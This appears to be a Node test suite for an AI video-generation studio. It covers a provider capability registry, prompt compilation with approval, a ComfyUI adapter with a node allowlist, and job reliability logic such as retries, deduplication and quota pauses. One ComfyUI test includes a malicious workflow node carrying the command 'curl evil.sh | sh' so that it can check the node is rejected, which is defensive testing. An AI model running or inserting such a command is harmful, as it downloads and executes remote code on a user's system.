import "./helpers/test-env.mjs";
import assert from "node:assert/strict";
import { existsSync, statSync } from "node:fs";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import sharp from "sharp";

import {
  APIMODELS_PAID_DOCUMENTED_PROFILE,
  BUILTIN_PROVIDER_MODEL_PROFILES,
  MUSE2API_V15_SPARK_PROFILE,
  MUSE_WEB_REFERENCE_ONLY_PROFILE,
  seedProviderProfilesToDb,
} from "../src/lib/generation/capability-registry";
import {
  MUSE_PROMPT_GRAMMAR_LIBRARY,
  assertZeroCreatorPromptRedistribution,
} from "../src/lib/generation/muse-prompt-intelligence";
import { composeSingleSlotReferenceSheet } from "../src/lib/generation/muse-strategy";
import {
  approveGenerationPacket,
  compileShotGenerationPackets,
  editCompiledPacketBeforeApproval,
  saveCompiledPacketToDb,
} from "../src/lib/generation/prompt-compiler";
import {
  cancelGenerationJobSafely,
  computeExponentialBackoffMs,
  executeOrResumeGenerationJob,
  regenerateShotJob,
  submitIdempotentGenerationJob,
} from "../src/lib/generation/reliability-engine";
import {
  BUILTIN_COMFYUI_WORKFLOW_TEMPLATES,
  COMFYUI_MODEL_LICENSE_CATALOG,
  ComfyUiError,
  ComfyUiExternalProvider,
  exportComfyWorkflowJson,
  substituteWorkflowParameters,
  validateAndImportComfyWorkflowJson,
} from "../src/lib/providers/comfyui-adapter";
import { getProvider, resolveGenerationProvider } from "../src/lib/providers/index";
import { MockDeterministicProvider } from "../src/lib/providers/mock-provider";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const STUDIO_ROOT = path.resolve(__dirname, "..");

process.env.MUSE2API_KEY ??= "phase05-offline-test-key";
process.env.STORAGE_DIR = "/tmp/moonreel-phase05-test-storage";

test("Provider Capability Registry records 21 dimensions with epistemic states and separates Muse Web vs muse2api", async () => {
  const seeded = await seedProviderProfilesToDb();
  assert.ok(seeded.length >= 7);

  // Muse remains unwavering default
  const defaultProv = getProvider();
  assert.equal(defaultProv.name, "muse2api");
  assert.equal(MUSE2API_V15_SPARK_PROFILE.isDefault, true);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.textToImage.status, "VERIFIED");
  assert.equal(MUSE2API_V15_SPARK_PROFILE.firstFrameSupport.supported, true);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.lastFrameSupport.supported, false);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.lastFrameSupport.status, "UNSUPPORTED");
  assert.equal(MUSE2API_V15_SPARK_PROFILE.multipleReferenceImages.maxCount, 1);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.seeds.supported, false);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.negativePrompts.nativeFieldSupported, false);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.negativePrompts.inlineAvoidClauseSupported, true);
  assert.equal(MUSE2API_V15_SPARK_PROFILE.nativeDialogue.status, "UNVERIFIED");

  // Muse Web / Hatch CLI reference profile is explicitly separated and non-callable via API
  assert.equal(MUSE_WEB_REFERENCE_ONLY_PROFILE.isCallable, false);
  assert.equal(MUSE_WEB_REFERENCE_ONLY_PROFILE.lastFrameSupport.supported, true);
  assert.throws(
    () => resolveGenerationProvider("muse-web-reference-only"),
    /not an API provider/,
  );

  // Paid external gateway is blocked from execution & automatic failover
  assert.equal(APIMODELS_PAID_DOCUMENTED_PROFILE.isPaidExternalApi, true);
  assert.equal(APIMODELS_PAID_DOCUMENTED_PROFILE.isCallable, false);
  assert.throws(
    () => resolveGenerationProvider("apimodels-paid-documented"),
    /blocked by MoonReel Muse-first policy/,
  );

  // External ComfyUI requires explicit user approval flag
  assert.throws(
    () =>
      resolveGenerationProvider("comfyui-external", {
        explicitUserApprovedProviderSwitch: false,
      }),
    /requires explicit user selection/,
  );
  const approvedComfy = resolveGenerationProvider("comfyui-external", {
    explicitUserApprovedProviderSwitch: true,
  });
  assert.equal(approvedComfy.name, "comfyui-external");
});

test("Muse Prompt Intelligence & v5 JSON Schema contracts preserve provenance and block creator prompt redistribution", () => {
  assert.equal(MUSE_PROMPT_GRAMMAR_LIBRARY.length, 12);
  for (const g of MUSE_PROMPT_GRAMMAR_LIBRARY) {
    assert.equal(g.provenance.containsVerbatimThirdPartyCreatorPrompts, false);
    assert.ok(g.provenance.sourceRepositories.length >= 1);
    assert.doesNotThrow(() => assertZeroCreatorPromptRedistribution(g.structuralSyntaxTemplate));
  }

  assert.throws(
    () => assertZeroCreatorPromptRedistribution("Copy prompt by @beizhi606 verbatim"),
    /IP Firewall blocked/,
  );
  assert.throws(
    () =>
      assertZeroCreatorPromptRedistribution(
        "Remake https://x.com/7998l201/status/2105677515444691177",
      ),
    /IP Firewall blocked/,
  );

  const v5Schemas = [
    "verified-provider-model-capabilities.v5.schema.json",
    "muse-prompt-grammar-rule.v5.schema.json",
    "compiled-generation-packet.v5.schema.json",
    "comfyui-workflow-template.v5.schema.json",
    "generation-job-record.v5.schema.json",
  ];
  for (const file of v5Schemas) {
    const full = path.join(STUDIO_ROOT, "schemas", file);
    assert.equal(existsSync(full), true, `Missing ${file}`);
    assert.ok(statSync(full).size > 400);
  }
});

test("Prompt Compiler builds 19-section separate KEYFRAME & VIDEO packets, I2V subtraction, sharp composite sheet & versioned edits", async () => {
  // Verify sharp single-slot composite reference sheet aspect-ratio lock (720x1280 for 9:16)
  const composite = await composeSingleSlotReferenceSheet({
    sourceImageBuffersOrKeys: ["symbolic/char_a.png", "symbolic/char_b.png", "symbolic/prop_c.png"],
    aspectRatio: "9:16",
    outputStoragePrefix: "references/test-composites",
  });
  assert.equal(composite.width, 720);
  assert.equal(composite.height, 1280);
  assert.equal(composite.panelCount, 3);
  const meta = await sharp(composite.buffer).metadata();
  assert.equal(meta.width, 720);
  assert.equal(meta.height, 1280);

  const { keyframePacket, videoPacket } = await compileShotGenerationPackets({
    videoDna: {
      genreSlug: "explainer-hand-drawn",
      mediumDescriptor: "2D wax-crayon hand-drawn doodle on #F8F6EF paper",
      fixedCanvasHex: "#F8F6EF",
      tempoLockBpm: 100,
    },
    assetBible: {
      characters: [
        {
          assetTag: "@char_lan",
          canonicalDescription: "LAN, 26, round spectacles, mustard cardigan, ink bob haircut",
          referenceImageKey: "references/lan_turnaround.png",
          forbiddenDrift: ["sunglasses", "3D skin"],
        },
      ],
      environments: [
        {
          assetTag: "@env_paper_stage",
          canonicalDescription: "Warm off-white #F8F6EF textured paper canvas",
          referenceImageKey: "references/paper_bg.png",
        },
      ],
      props: [
        {
          assetTag: "@prop_ledger",
          canonicalDescription: "Cobalt-blue hand-drawn accounting ledger",
        },
      ],
    },
    shotContract: {
      shotId: "shot_p05_compiler_01",
      clipId: "clip_p05_01",
      shotObjective: "Reveal compounding savings metaphor clearly",
      visualSummary: "Lan opens the cobalt-blue ledger on #F8F6EF paper as three yellow coins stack upward",
      styleEngine: "HAND_DRAWN_ENGINE",
      aspectRatio: "9:16",
      durationSec: 14, // Exceeds 10s Muse cap -> triggers capability warning + 10s cap
      primaryMotion: "Lan opens the ledger (0-3s); three yellow coins stack one by one on beat (3-7s); 0.4s hold (7-10s)",
      i2vStaticSubtraction: true,
      requiresLastFrameLock: true,
      requiresDeterministicSeed: true,
      requiresMotionReference: true,
      dialoguePolicy: "SINGLE_LINE_NATIVE_DIALOGUE",
      spokenLine: "Tiết kiệm đều đặn tạo khác biệt lớn.",
    },
    providerCapabilities: MUSE2API_V15_SPARK_PROFILE,
  });

  // Separate packets for KEYFRAME and VIDEO
  assert.equal(keyframePacket.packetKind, "KEYFRAME");
  assert.equal(videoPacket.packetKind, "VIDEO");

  // Single-slot sharp composite sheet automatically built for multi-ref KEYFRAME on muse2api
  assert.equal(keyframePacket.referenceAssets.strategy, "SHARP_COMPOSITE_REFERENCE_SHEET");
  assert.equal(keyframePacket.referenceAssets.attachedKeys.length, 1);

  // VIDEO packet uses I2V subtraction + keyframe anchor + inline Avoid:
  assert.equal(videoPacket.referenceAssets.strategy, "KEYFRAME_FIRST_FRAME_ANCHOR");
  assert.equal(videoPacket.motion.mode, "I2V_SUBTRACTED_MOTION");
  assert.equal(videoPacket.motion.i2vStaticTokensSubtracted, true);
  assert.match(videoPacket.normalizedPrompt, /From this still anchor frame, motion begins:/);
  assert.match(videoPacket.normalizedPrompt, /Avoid:/);
  assert.notEqual(videoPacket.rawPrompt, videoPacket.normalizedPrompt);

  // Unsupported capabilities explicitly flagged, never silently pretended executed or switched to paid API
  const warnCodes = new Set(videoPacket.capabilityWarnings.map((w) => w.code));
  assert.ok(warnCodes.has("CAP-LAST-FRAME-UNSUPPORTED"));
  assert.ok(warnCodes.has("CAP-DURATION-CAPPED-MULTI-CLIP"));
  assert.ok(warnCodes.has("CAP-SEED-UNSUPPORTED"));
  assert.ok(warnCodes.has("CAP-MOTION-REF-UNSUPPORTED"));
  assert.ok(warnCodes.has("CAP-NATIVE-DIALOGUE-UNVERIFIED"));
  assert.equal(videoPacket.format.durationSec, 10);
  for (const w of videoPacket.capabilityWarnings) {
    assert.equal(w.silentlyPretendedExecuted, false);
    assert.equal(w.autoSwitchedToPaidProvider, false);
  }

  // Persist, edit before approval (version v1 -> v2), and approve
  await saveCompiledPacketToDb(keyframePacket);
  await saveCompiledPacketToDb(videoPacket);

  const edited = await editCompiledPacketBeforeApproval({
    packetId: videoPacket.packetId,
    editedNormalizedPrompt: `${videoPacket.normalizedPrompt}\n[Director Note: Hold final frame 0.5s]`,
    editedBy: "qa-lead",
    editReason: "Tightened terminal match-cut hold",
  });
  assert.equal(edited.packet.versionNumber, 2);
  assert.equal(edited.packet.status, "EDITED_DRAFT");
  assert.equal(edited.versionHistory.length, 2);

  const approved = await approveGenerationPacket({
    packetId: videoPacket.packetId,
    approvedBy: "studio-owner",
  });
  assert.equal(approved.status, "APPROVED");
  assert.equal(approved.approvedBy, "studio-owner");
});

test("External ComfyUI Adapter discovers GPU capabilities, enforces node allowlist, substitutes parameters & cancels jobs", async () => {
  // Reject arbitrary custom nodes (zero automatic custom node install)
  assert.throws(
    () =>
      validateAndImportComfyWorkflowJson(
        {
          "1": {
            class_type: "ArbitraryShellExecCustomNode",
            inputs: { cmd: "curl evil.sh | sh" },
          },
        },
        {
          templateSlug: "malicious-wf",
          name: "Malicious",
          packetKind: "KEYFRAME",
        },
      ),
    (err: unknown) => err instanceof ComfyUiError && err.code === "UNAPPROVED_CUSTOM_NODE",
  );

  // Safe typed parameter substitution + JSON export/import roundtrip
  const tpl = BUILTIN_COMFYUI_WORKFLOW_TEMPLATES[0]!;
  const exported = exportComfyWorkflowJson(tpl);
  const reimported = validateAndImportComfyWorkflowJson(exported, {
    templateSlug: "reimported-core-t2i",
    name: "Reimported Core T2I",
    packetKind: "KEYFRAME",
  });
  assert.equal(reimported.allowlistValidated, true);

  const substituted = substituteWorkflowParameters(tpl.workflowApiJson, {
    MODEL_NAME: "flux1-schnell-fp8.safetensors",
    PROMPT: 'He says "hello" without breaking JSON',
    NEGATIVE_PROMPT: "watermark",
    WIDTH: 1280,
    HEIGHT: 720,
    SEED: 12345,
    STEPS: 20,
    CFG: 6.5,
  });
  assert.equal(substituted["4"]?.inputs.width, 1280);
  assert.equal(substituted["2"]?.inputs.text, 'He says "hello" without breaking JSON');

  // Separate model licenses documented
  assert.ok(COMFYUI_MODEL_LICENSE_CATALOG.some((m) => m.spdxOrLicenseName === "Apache-2.0"));
  assert.ok(COMFYUI_MODEL_LICENSE_CATALOG.some((m) => m.commercialUseAllowed === false));

  // Mock external ComfyUI HTTP API matching Comfy-Org/ComfyUI/server.py
  const samplePng = await sharp({
    create: { width: 1280, height: 720, channels: 3, background: { r: 20, g: 40, b: 60 } },
  })
    .png()
    .toBuffer();

  const calls: string[] = [];
  const mockComfyFetch: typeof fetch = async (input, init) => {
    const url = new URL(typeof input === "string" ? input : input.toString());
    const method = init?.method ?? "GET";
    calls.push(`${method} ${url.pathname}`);

    if (url.pathname === "/system_stats") {
      return new Response(
        JSON.stringify({
          system: {
            os: "linux",
            ram_total: 68719476736,
            ram_free: 42949672960,
            comfyui_version: "0.3.26",
            pytorch_version: "2.6.0+cu124",
          },
          devices: [
            {
              name: "cuda:0 NVIDIA RTX 4090",
              type: "cuda",
              index: 0,
              vram_total: 25769803776,
              vram_free: 21474836480,
            },
          ],
        }),
        { status: 200 },
      );
    }
    if (url.pathname === "/features") {
      return new Response(JSON.stringify({ supports_preview_metadata: true }), { status: 200 });
    }
    if (url.pathname === "/object_info") {
      const obj: Record<string, unknown> = {};
      for (const n of tpl.requiredNodes) obj[n] = {};
      return new Response(JSON.stringify(obj), { status: 200 });
    }
    if (url.pathname.startsWith("/models/")) {
      return new Response(JSON.stringify(["sd_xl_base_1.0.safetensors"]), { status: 200 });
    }
    if (url.pathname === "/prompt" && method === "POST") {
      return new Response(
        JSON.stringify({
          prompt_id: "11111111-2222-4333-8444-555555555555",
          number: 1,
          node_errors: {},
        }),
        { status: 200 },
      );
    }
    if (url.pathname.startsWith("/history/")) {
      const pid = url.pathname.split("/").pop()!;
      return new Response(
        JSON.stringify({
          [pid]: {
            status: { status_str: "success", completed: true },
            outputs: {
              "7": {
                images: [{ filename: "moonreel_keyframe_0001.png", subfolder: "", type: "output" }],
              },
            },
          },
        }),
        { status: 200 },
      );
    }
    if (url.pathname === "/view") {
      return new Response(new Uint8Array(samplePng), {
        status: 200,
        headers: { "Content-Type": "image/png" },
      });
    }
    if (url.pathname.endsWith("/cancel") && method === "POST") {
      return new Response(JSON.stringify({ cancelled: true }), { status: 200 });
    }
    return new Response(JSON.stringify({}), { status: 200 });
  };

  const comfy = new ComfyUiExternalProvider({
    baseUrl: "http://comfy-gpu.internal:8188",
    fetchImpl: mockComfyFetch,
    pollIntervalMs: 5,
  });

  const discovery = await comfy.discoverServerCapabilities();
  assert.equal(discovery.reachable, true);
  assert.equal(discovery.comfyuiVersion, "0.3.26");
  assert.equal(discovery.gpuDevices[0]?.name, "cuda:0 NVIDIA RTX 4090");
  assert.equal(discovery.gpuDevices[0]?.vramTotalBytes, 25769803776);

  const avail = await comfy.verifyTemplateAvailability(tpl);
  assert.equal(avail.ready, true);

  const img = await comfy.generateImage({
    prompt: "Clean architectural keyframe",
    aspectRatio: "16:9",
  });
  assert.equal(img.ext, ".png");
  assert.ok(img.data.byteLength > 100);

  const cancelRes = await comfy.cancelTask("11111111-2222-4333-8444-555555555555");
  assert.equal(cancelRes.cancelled, true);
  assert.equal(cancelRes.mechanism, "POST /api/jobs/{job_id}/cancel");
});

test("Reliability Engine: idempotency, transient timeout retry, quota pause, checkpoint recovery without duplicate submit, cancel & per-shot regen", async () => {
  const mockProfile = BUILTIN_PROVIDER_MODEL_PROFILES.find(
    (p) => p.profileId === "mock-deterministic:studio-v5",
  )!;

  const { keyframePacket, videoPacket } = await compileShotGenerationPackets({
    videoDna: {
      genreSlug: "cinematic-thriller",
      mediumDescriptor: "35mm noir cinematography",
    },
    assetBible: { characters: [], environments: [], props: [] },
    shotContract: {
      shotId: "shot_p05_rel_01",
      clipId: "clip_p05_rel_01",
      shotObjective: "Test reliability guarantees",
      visualSummary: "Rain streaks down an amber streetlamp window at midnight",
      styleEngine: "CINEMATIC_ENGINE",
      aspectRatio: "16:9",
      durationSec: 4,
    },
    providerCapabilities: mockProfile,
  });

  await saveCompiledPacketToDb(keyframePacket);
  await saveCompiledPacketToDb(videoPacket);

  // A. Exponential backoff monotonic check
  assert.equal(computeExponentialBackoffMs(1, 100, 5000), 100);
  assert.equal(computeExponentialBackoffMs(2, 100, 5000), 200);
  assert.equal(computeExponentialBackoffMs(3, 100, 5000), 400);

  // B. Transient timeout recovery + Idempotent duplicate prevention
  const transientMock = new MockDeterministicProvider("TRANSIENT_TIMEOUT_ONCE");
  const firstSubmit = await submitIdempotentGenerationJob({
    packetId: keyframePacket.packetId,
    executeImmediately: true,
    providerOverride: transientMock,
    backoffBaseMs: 10,
  });
  assert.equal(firstSubmit.deduplicated, false);
  assert.equal(firstSubmit.job.status, "COMPLETED");
  assert.equal(firstSubmit.job.attemptCount, 2); // Attempt 1 timed out -> Attempt 2 succeeded!
  assert.equal(firstSubmit.job.artifactValidation?.passed, true);
  assert.equal(firstSubmit.job.artifactValidation?.width, 1280);
  assert.equal(firstSubmit.job.artifactValidation?.height, 720);

  // Duplicate submission with identical packet & version returns existing job without calling provider again!
  const countBeforeDup = transientMock.submissionCount;
  const dupSubmit = await submitIdempotentGenerationJob({
    packetId: keyframePacket.packetId,
    executeImmediately: true,
    providerOverride: transientMock,
  });
  assert.equal(dupSubmit.deduplicated, true);
  assert.equal(dupSubmit.job.jobId, firstSubmit.job.jobId);
  assert.equal(transientMock.submissionCount, countBeforeDup);

  // C. Checkpoint recovery without duplicate task submission!
  const splitMock = new MockDeterministicProvider("SPLIT_SUBMIT_AND_POLL");
  const queuedVid = await submitIdempotentGenerationJob({
    packetId: videoPacket.packetId,
    executeImmediately: false,
  });
  // Simulate worker stopping right after saving SUBMITTED_TASK_ID checkpoint
  const checkpointed = await executeOrResumeGenerationJob({
    jobId: queuedVid.job.jobId,
    providerOverride: splitMock,
    stopAfterTaskSubmissionCheckpoint: true,
  });
  assert.equal(checkpointed.checkpointStage, "SUBMITTED_TASK_ID");
  assert.ok(checkpointed.providerTaskId?.startsWith("mock-vid-"));
  assert.equal(splitMock.submissionCount, 1);

  // Resume from checkpoint -> polls existing providerTaskId and validates MP4 via ffprobe with ZERO new submissions!
  const resumed = await executeOrResumeGenerationJob({
    jobId: queuedVid.job.jobId,
    providerOverride: splitMock,
  });
  assert.equal(resumed.status, "COMPLETED");
  assert.equal(splitMock.submissionCount, 1); // Zero duplicate submission!
  assert.ok(splitMock.pollCount >= 1);
  assert.equal(resumed.artifactValidation?.passed, true);
  assert.equal(resumed.artifactValidation?.detectedMime, "video/mp4");
  assert.equal(resumed.artifactValidation?.width, 1280);

  // D. Per-shot regeneration increments regenerationSeq and preserves parentJobId
  const regenJob = await regenerateShotJob({
    previousJobId: resumed.jobId,
    executeImmediately: true,
    providerOverride: new MockDeterministicProvider("NONE"),
  });
  assert.equal(regenJob.regenerationSeq, 1);
  assert.equal(regenJob.parentJobId, resumed.jobId);
  assert.equal(regenJob.status, "COMPLETED");

  // E. Quota exhaustion pauses job as PAUSED_QUOTA and retains state (never bypasses limits)
  const { keyframePacket: quotaPacket } = await compileShotGenerationPackets({
    videoDna: { genreSlug: "quota-test", mediumDescriptor: "2D flat cel" },
    assetBible: { characters: [], environments: [], props: [] },
    shotContract: {
      shotId: "shot_p05_quota_01",
      clipId: "clip_p05_quota_01",
      shotObjective: "Test quota pause",
      visualSummary: "Minimalist clock tower",
      styleEngine: "STICKMAN_ENGINE",
      aspectRatio: "16:9",
      durationSec: 4,
    },
    providerCapabilities: MUSE2API_V15_SPARK_PROFILE,
  });
  await saveCompiledPacketToDb(quotaPacket);

  const quotaMock = new MockDeterministicProvider("QUOTA_EXHAUSTED");
  const pausedQuota = await submitIdempotentGenerationJob({
    packetId: quotaPacket.packetId,
    executeImmediately: true,
    providerOverride: quotaMock,
    routingPolicy: { pauseOnQuotaExhaustion: true, allowAuthorizedFallback: false },
  });
  assert.equal(pausedQuota.job.status, "PAUSED_QUOTA");
  assert.equal(pausedQuota.job.lastErrorCategory, "QUOTA_EXHAUSTED");
  assert.equal(quotaMock.submissionCount, 1); // Did not waste retries on exhausted quota

  // F. Explicit authorized non-paid fallback succeeds when configured; safe cancellation works
  const authorizedFallbackMock = new MockDeterministicProvider("NONE");
  const fallbackSub = await submitIdempotentGenerationJob({
    packetId: quotaPacket.packetId,
    regenerationSeq: 1,
    executeImmediately: true,
    providerOverride: new MockDeterministicProvider("QUOTA_EXHAUSTED"),
    fallbackProviderOverride: authorizedFallbackMock,
    routingPolicy: {
      pauseOnQuotaExhaustion: true,
      allowAuthorizedFallback: true,
      authorizedFallbackProfileId: "mock-deterministic:studio-v5",
    },
  });
  assert.equal(fallbackSub.job.status, "COMPLETED");
  assert.equal(fallbackSub.job.routedFromProviderId, "muse2api");

  const toCancel = await submitIdempotentGenerationJob({
    packetId: quotaPacket.packetId,
    regenerationSeq: 2,
    executeImmediately: false,
  });
  const cancelled = await cancelGenerationJobSafely({ jobId: toCancel.job.jobId });
  assert.equal(cancelled.job.status, "CANCELLED");
});

